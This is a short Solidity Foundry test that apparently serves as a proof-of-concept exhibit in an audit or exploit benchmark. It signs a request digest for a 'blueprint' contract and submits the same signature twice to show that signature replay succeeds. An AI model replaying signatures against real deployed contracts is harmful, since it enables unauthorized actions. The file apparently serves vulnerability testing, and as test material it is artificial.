// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";
import "forge-std/Test.sol";

contract Exploit_439_L07_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_victim_signature", 1);
        _impact("sig_replay", 1);

        uint256 pk = 0xA11CE;
        address bob = vm.addr(pk);
        _attacker(bob);

        bytes32 pid = keccak256("replay-project");
        string memory rec = "base64RecParam";
        string memory url = "https://example.com";

        bytes32 digest = blueprint.getRequestProposalDigest(pid, rec, url);
        (uint8 v, bytes32 r, bytes32 s) = vm.sign(pk, digest);
        bytes memory sig = abi.encodePacked(r, s, v);

        vm.startPrank(bob);
        bytes32 req1 = blueprint.createProjectIDAndProposalRequestWithSig(pid, rec, url, sig);
        assertTrue(req1 != bytes32(0), "first call failed");

        // Replay the exact same signature and parameters
        bytes32 req2 = blueprint.createProjectIDAndProposalRequestWithSig(pid, rec, url, sig);
        vm.stopPrank();
        assertTrue(req2 != bytes32(0), "replay failed");
    }
}
